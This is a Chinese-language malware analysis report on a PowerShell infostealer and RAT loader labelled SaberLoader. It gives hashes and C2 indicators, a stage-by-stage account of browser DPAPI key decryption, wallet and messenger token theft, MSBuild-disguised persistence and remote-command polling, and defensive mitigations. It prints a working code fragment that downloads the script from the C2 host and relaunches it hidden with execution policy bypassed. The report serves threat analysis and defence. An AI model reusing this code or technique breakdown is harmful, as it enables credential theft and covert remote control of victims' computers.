# [sample] Windows 2026-12 SaberLoader 印尼语注释 ghfarm C2 采集后门与 sslip.io 泛解析隐藏重启实样（dae61e2e）

* **攻击类型**：其他用户行为诱骗（Windows PowerShell 隐身自重启加载器、浏览器与钱包凭据窃密及常驻 HTTP RAT 远控 · Execution / Persistence / Defense Evasion / Credential Access / Command and Control）
* **活跃时间与地区**：2026-12-05 首次捕获（MalwareBazaar 归档，情报标签 `ps1, SaberLoader`） · 脚本内含印尼语开发者注释（`# hidup mandiri: relaunch tersembunyi lalu induk keluar`、`# kunci DPAPI browser (untuk dekripsi cookie/login)` 等），面向 Windows PowerShell 5.x 桌面终端；具体发案数、感染量与涉案金额未披露
* **涉事软件与样本**：明文 PowerShell 脚本载荷（内部自称 `ghfarm collector — PS5 compatible`，`$rid = 'Nova-loader'`，体积 `8,777` 字节，`198` 行） · 伪装持久化目录与启动项名：`%APPDATA%\MSBuild<hash%100>\run.ps1`、`HKCU\...\Run\MSBuildHelper<hash%100>`、计划任务 `MSBuildTask<hash%100>` · 恶意家族标注 `SaberLoader` / `SaberLoader-Ghfarm-PS1` · C2 与外网 IP 查询端点（已去活）：`hxxps://195[.]178[.]110[.]200[.]sslip[.]io`（自定义 UA `Mozilla/5.0 (Windows NT 10.0; Win64; x64) ghfarm`，共享密钥 `$key = 'xNkKRU-uALKd5DQ8yTts0cfJ'`）、`hxxps://api[.]ipify[.]org?format=json` · 样本 SHA-256：`dae61e2e60f3a103fe043a2d533a28550c8ce0d80fcf185fac5b493241085f69`（MD5：`c13ac481f3975a4b02697009fc36176a`；加密归档 ZIP SHA-256：`07fd1dc24a5bbfd5f58c05007da2cff01fdff8d2a49ef766a55b3a90ad4d3493`，MD5：`8a2ca417de61d8379b091f7fd6bcf426`，体积 `3,612` 字节） · 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/SaberLoader-Ghfarm-PS1_dae61e2e60f3_dae61e2e60f3a103fe043a2d533a28550c8ce0d80fcf185fac5b493241085f69.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/SaberLoader-Ghfarm-PS1_dae61e2e60f3a103.ps1`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：社工投递启动与环境变量门控隐身重启

* **行为序列与强迫交互**：
  1. 依据原样本归档记录，攻击者通过前端钓鱼脚本或社工命令投递流程触发执行 `8,777` 字节的纯文本 PowerShell 载荷（`dae61e2e...ps1`）；本地样本本身为命令行执行脚本，不包含任何浏览器登录框、假密码弹窗或前端图形交互界面。
  2. 脚本入口首先设置 `$ErrorActionPreference = 'SilentlyContinue'` 并硬编码标识 `$rid = 'Nova-loader'` 与泛解析 C2 地址 `hxxps://195[.]178[.]110[.]200[.]sslip[.]io`。
  3. 随后检测环境变量 `$env:G_DET` 是否为空：若尚未置位，则置位 `$env:G_DET = '1'`，生成 `6` 位随机小写字母后缀构造临时路径 `%TEMP%\g_Novaloader_<随机6字符>.ps1`，从远端 `$host_/c/Nova-loader.ps1` 重新拉取脚本并执行 `Start-Process powershell -ArgumentList '-NoP', '-Exec', 'Bypass', '-WindowStyle', 'Hidden', '-File', $self -WindowStyle Hidden`，随后立即退出原父进程，切断初始诱饵进程树关联。
  4. 隐身子进程启动后，创建跨会话互斥体 `Global\g_Novaloader`（等待 `2000` ms）确保单实例驻留。
* **真实诱骗原话 / 界面文案**：原文未披露前置投递诱饵文案（本地 `.ps1` 实样为纯命令行后台脚本，不含面向受害者的 UI 提示文本）。

#### 阶段 2：全量浏览器凭据收集、DPAPI 主密钥解密与钱包/会话窃取

* **行为序列与强迫交互**：
  1. 载荷在 `%TEMP%\g_<8位GUID>\loot` 下创建分级目录，先遍历 Chromium 系 `6` 款浏览器（`chrome`、`edge`、`brave`、`opera`、`vivaldi`、`chromium`）的 `User Data` 目录，批量复制 `Local State` 及 `Default`、`Profile 1`~`Profile 3` 下的 `Login Data`、`Cookies`、`Network\Cookies`、`Web Data`、`History`、`Bookmarks`、`Preferences` 与 `Local Storage\leveldb`。
  2. 脚本加载 `System.Security` 程序集，读取各浏览器 `Local State` 中的 `os_crypt.encrypted_key` 字段，跳过前 `5` 字节（`DPAPI` 头部标识）后直接调用 `[System.Security.Cryptography.ProtectedData]::Unprotect(..., $null, 'CurrentUser')` 在受害者当前用户上下文实时解密出浏览器主密钥，并落盘保存为 `_keys\keys.json`。
  3. 进一步使用上限 `20 MB`、单目录最多 `40` 个文件的 `Grab()` 辅助函数，横向搜刮以下本地高价值数据：
     - **Firefox**：`%APPDATA%\Mozilla\Firefox\Profiles`；
     - **加密钱包**：`%APPDATA%\Exodus\exodus.wallet`、`%APPDATA%\Electron Wallet`、`%LOCALAPPDATA%\Programs\Exodus`、`%APPDATA%\Bitcoin`、`%APPDATA%\Ethereum`；
     - **即时通讯令牌与会话**：`discord`、`discordcanary`、`Lightcord` 的 `Local Storage\leveldb` 与 `Telegram Desktop\tdata`；
     - **游戏平台凭据**：`C:\Program Files (x86)\Steam\config`、`ssfn*` 授权文件，以及 `%LOCALAPPDATA%\Roblox\LocalStorage\RobloxCookies.dat`；
     - **桌面轻文档**：当前用户桌面目录下的非目录文件。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：主机画像采集、MSBuild 伪装持久化与加密回传

* **行为序列与强迫交互**：
  1. 通过 WMI/CIM 接口收集主机元数据，包括当前用户名、主机名、操作系统及版本号、所属域、CPU 型号、物理内存容量（GB）、`root/SecurityCenter2` 中的 `AntiVirusProduct` 杀软名称、管理员权限状态，以及请求 `hxxps://api[.]ipify[.]org?format=json` 获取外网出口 IP。
  2. 将自身再次持久化落地至 `%APPDATA%\MSBuild<abs(hash)%100>\run.ps1`，同时写入注册表自启动项 `HKCU:\Software\Microsoft\Windows\CurrentVersion\Run\MSBuildHelper<abs(hash)%100>`，并调用 `schtasks /Create /F /SC ONLOGON /TN MSBuildTask<abs(hash)%100>` 注册登录触发计划任务，以 `MSBuild` 开发工具命名掩护长期驻留。
  3. 调用 `Compress-Archive` 将全部窃取目录压缩为 `loot.zip` 后转为 Base64，与主机 `meta` 对象组装为 JSON 并通过 `ghfarm` UA POST 上传至 `hxxps://195[.]178[.]110[.]200[.]sslip[.]io/c/ingest/Nova-loader`，上传完毕后立即递归删除临时工作目录 `$work`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：基于 `sslip.io` 的常驻 RAT 指令轮询与远控回传

* **行为序列与强迫交互**：
  1. 初始窃密回传结束后，脚本生成 `10` 位随机实例 ID，进入最多 `8,000` 轮的常驻监听循环，每次休眠 `7`~`14` 秒随机间隔后向 `hxxps://195[.]178[.]110[.]200[.]sslip[.]io/c/task/Nova-loader` 拉取 JSON 指令 `$t.cmd`。
  2. 根据返回指令分支执行以下远控能力：
     - `__shot__`：调用 `System.Windows.Forms` 与 `System.Drawing` 截取主屏幕全屏图像，以 PNG 格式 Base64 编码 POST 上传至 `/c/shot/Nova-loader`；
     - `__update__`：从 `/c/Nova-loader.ps1` 拉取新版本覆盖当前脚本 `$PSCommandPath`；
     - `__cmd__ <指令>`：通过 `cmd /c` 执行系统命令并捕获输出；
     - **默认分支**：直接调用 `Invoke-Expression $t.cmd` 在内存中执行任意 PowerShell 代码。
  3. 执行输出截断至 `300,000` 字符以内，以 `[<实例ID>] <指令>\n<输出>` 纯文本格式 POST 回传至 `/c/out/Nova-loader`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **本地实样关键代码片段（提取自 `SaberLoader-Ghfarm-PS1_dae61e2e60f3a103.ps1`，`8,777` 字节，已保留完整原始结构，IP 与端点均仅作静态展示）**：

```powershell
# ghfarm collector — PS5 compatible
$ErrorActionPreference = 'SilentlyContinue'
$rid   = 'Nova-loader'
$host_ = 'https://195.178.110.200.sslip.io'
$key   = 'xNkKRU-uALKd5DQ8yTts0cfJ'
$ua    = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) ghfarm'

# hidup mandiri: relaunch tersembunyi lalu induk keluar
if (-not $env:G_DET) {
    $env:G_DET = '1'
    $suf = -join ((1..6) | ForEach-Object { [char](97 + (Get-Random -Maximum 26)) })
    $self = Join-Path $env:TEMP ('g_' + ($rid -replace '[^A-Za-z0-9]', '') + '_' + $suf + '.ps1')
    iwr -useb "$host_/c/$rid.ps1" -OutFile $self
    Start-Process powershell -ArgumentList '-NoP', '-Exec', 'Bypass', '-WindowStyle', 'Hidden', '-File', $self -WindowStyle Hidden
    exit
}
```

* **静态结构与对抗机理分析**：
  * **IP 泛解析域名掩护**：利用合法开发调试服务 `sslip.io` 将硬编码 C2 IP（`195[.]178[.]110[.]200`）包装为标准 HTTPS 主机名 `195[.]178[.]110[.]200[.]sslip[.]io`，无需购买域名即可绕过部分针对裸 IP 外连或新注册域名的启发式拦截。
  * **进程树脱壳与多维身份伪装**：通过 `$env:G_DET` 门控隐藏子进程重启使初始投递进程快速退出；持久化名称借用 `MSBuild` / `MSBuildHelper` / `MSBuildTask` 伪装为 Visual Studio/Windows 编译工具组件。
  * **双栖能力集成**：同一 `198` 行明文脚本同时完成 Chromium DPAPI 离线解钥、多钱包与即时通讯令牌收割，以及支持屏幕截图、热更新与 `Invoke-Expression` 的完整 HTTP 轮询远控。
* **防御缓解措施**：
  * 在终端行为与网络策略层对 PowerShell 进程发起 `*.sslip.io`、`*.nip.io`、`*.xip.io` 等 IP 泛解析域名的请求实施高危阻断，重点监控携带 `-NoP -Exec Bypass -WindowStyle Hidden` 与环境变量自重启标记的进程链。
  * 对调用 `ProtectedData::Unprotect` 读取浏览器 `Local State` 并批量访问 `Login Data`、钱包目录与 `SecurityCenter2` 杀软查询的脚本执行实时拦截。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇依据原有样本归档记录及本地落盘实样明文脚本静态核验整理）。
* **真实下载样本**：
  * **MalwareBazaar 样本归档**：[https://bazaar.abuse.ch/sample/dae61e2e60f3a103fe043a2d533a28550c8ce0d80fcf185fac5b493241085f69/](https://bazaar.abuse.ch/sample/dae61e2e60f3a103fe043a2d533a28550c8ce0d80fcf185fac5b493241085f69/)（来源池：`live_malwarebazaar` · 标签：`ps1, SaberLoader`）
  * **完整 SHA-256 与校验**：解包 `.ps1` SHA-256 `dae61e2e60f3a103fe043a2d533a28550c8ce0d80fcf185fac5b493241085f69`（MD5：`c13ac481f3975a4b02697009fc36176a`，`8,777` 字节）；原始加密归档 ZIP SHA-256 `07fd1dc24a5bbfd5f58c05007da2cff01fdff8d2a49ef766a55b3a90ad4d3493`（MD5：`8a2ca417de61d8379b091f7fd6bcf426`，`3,612` 字节）
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/SaberLoader-Ghfarm-PS1_dae61e2e60f3_dae61e2e60f3a103fe043a2d533a28550c8ce0d80fcf185fac5b493241085f69.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/SaberLoader-Ghfarm-PS1_dae61e2e60f3a103.ps1`
  * **关联本地历史归档路径**：`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\dae61e2e60f3a103\dae61e2e60f3a103fe043a2d533a28550c8ce0d80fcf185fac5b493241085f69.ps1`；`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\dae61e2e60f3a103fe043a2d533a28550c8ce0d80fcf185fac5b493241085f69.zip`
